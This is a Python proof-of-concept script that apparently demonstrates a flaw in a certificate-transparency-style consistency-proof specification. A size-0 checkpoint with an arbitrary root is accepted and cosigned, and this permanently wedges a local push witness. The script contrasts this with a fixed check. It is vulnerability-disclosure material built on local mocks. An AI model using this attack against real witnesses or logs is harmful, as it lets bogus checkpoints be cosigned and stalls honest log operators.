#!/usr/bin/env python3
"""PoC 08: Literal Section 4.4.3 Step 2 Consistency Proof Bug (n=0 Root Bypass).

Demonstrates that literal Section 4.4.3 Step 2 returns True for:
    verify_consistency_proof(n=0, start=0, end=0, proof=[],
                             node_hash=HASH(""), root_hash=EVIL_32_BYTES)
because Step 2 validates only `proof == []` and `node_hash == HASH("")` while
completely ignoring `root_hash` when `n == 0`.

Impact on a fresh push-based Witness:
1. A bogus size-0 checkpoint with `root_hash = EVIL_32_BYTES` is ACCEPTED and
   cosigned by the literal witness, persisting `(size=0, root=EVIL_32_BYTES)`.
2. Every subsequent honest advancement (`0 -> 1`) FAILS permanently because the
   witness's persisted `prev_root = EVIL_32_BYTES != HASH("")` fails Step 2 —
   permanently wedging witness state for that log!
3. Fixing Step 2 (`if n == 0 and root_hash != HASH(""): fail`) prevents both.
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalCA,
    LocalPushWitness,
    TrustAnchorID,
    sha256_hash,
    verify_consistency_proof,
)


def run() -> dict:
    now = 1_796_000_000
    empty_hash = sha256_hash(b"")
    evil_root = b"\xde" * 32
    assert evil_root != empty_hash

    # 1. Direct Section 4.4.3 Step 2 differential
    literal_accepts = verify_consistency_proof(
        n=0,
        start=0,
        end=0,
        proof=[],
        node_hash=empty_hash,
        root_hash=evil_root,
        fix_empty_n0_bug=False,
    )
    fixed_accepts = verify_consistency_proof(
        n=0,
        start=0,
        end=0,
        proof=[],
        node_hash=empty_hash,
        root_hash=evil_root,
        fix_empty_n0_bug=True,
    )
    assert literal_accepts is True and fixed_accepts is False

    # 2. Downstream push-witness bogus size-0 cosignature + permanent state wedging
    ca_id = TrustAnchorID.parse("32473.8")
    w_id = TrustAnchorID.parse("32473.801")
    ca_kp = Ed25519KeyPair.deterministic("poc08-ca")
    w_kp = Ed25519KeyPair.deterministic("poc08-w1")

    ca = LocalCA(ca_id, ca_kp)
    w_key = CosignerKey(w_id, w_kp, role="witness")
    literal_witness = LocalPushWitness(
        w_key, {ca_id.to_bytes(): ca_kp.public_key}, fix_empty_n0_bug=False
    )
    fixed_witness = LocalPushWitness(
        w_key, {ca_id.to_bytes(): ca_kp.public_key}, fix_empty_n0_bug=True
    )

    # Push bogus size=0 checkpoint with EVIL_32_BYTES root hash
    bogus_ca_sig = ca.cosigner.sign_subtree(
        ca_id.log_id(1), 0, 0, evil_root, timestamp=now
    )
    ok_bogus_lit, _, w_bogus_sig = literal_witness.push_checkpoint(
        ca_id, 1, 0, evil_root, [], bogus_ca_sig, now, now
    )
    assert ok_bogus_lit and w_bogus_sig is not None
    assert literal_witness.state[ca_id.log_id(1).to_bytes()] == (0, evil_root)

    # Fixed witness rejects the bogus size-0 checkpoint immediately
    ok_bogus_fix, fix_reason, _ = fixed_witness.push_checkpoint(
        ca_id, 1, 0, evil_root, [], bogus_ca_sig, now, now
    )
    assert not ok_bogus_fix

    # Now honest CA appends entry 0 and tries to push valid 0 -> 1 checkpoint
    tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc08-honest").public_key,
        ["honest.example"],
        now - 60,
        now + 7 * 86400,
    )
    ca.append_leaf_cert(tpl)
    cp1 = ca.sign_checkpoint(now + 1)

    ok_lit_next, wedge_reason, _ = literal_witness.push_checkpoint(
        ca_id, 1, 1, cp1.root_hash, [], cp1.ca_signature, now + 1, now + 1
    )
    assert not ok_lit_next  # Permanently wedged!

    ok_fix_next, _, _ = fixed_witness.push_checkpoint(
        ca_id, 1, 1, cp1.root_hash, [], cp1.ca_signature, now + 1, now + 1
    )
    assert ok_fix_next  # Fixed witness advances cleanly!

    return {
        "poc": "PoC 08: Section 4.4.3 Step 2 (n=0) Root Bypass & Witness Wedge",
        "empty_hash": empty_hash.hex()[:16] + "..",
        "evil_root": evil_root.hex()[:16] + "..",
        "literal_verify_n0_evil_root": literal_accepts,
        "fixed_verify_n0_evil_root": fixed_accepts,
        "literal_witness_cosigned_bogus_n0": ok_bogus_lit,
        "literal_witness_wedged_on_honest_0_to_1": not ok_lit_next,
        "wedge_reason": wedge_reason,
        "fixed_witness_blocks_bogus_and_advances": (not ok_bogus_fix) and ok_fix_next,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
